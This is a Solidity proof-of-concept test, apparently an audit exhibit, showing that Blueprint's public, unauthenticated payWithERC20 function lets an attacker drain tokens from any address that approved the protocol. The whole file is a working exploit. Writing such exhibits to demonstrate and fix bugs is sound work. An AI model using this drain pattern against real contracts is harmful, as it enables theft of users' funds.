// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal setup: victim holds payment tokens and approves Blueprint so the
        // protocol can charge fees during normal agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // payWithERC20 is public and unauthenticated: anyone can pull tokens from
        // any address that has approved Blueprint, to any recipient.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - beforeBal, 1000e18, "attacker did not drain victim tokens");
    }
}
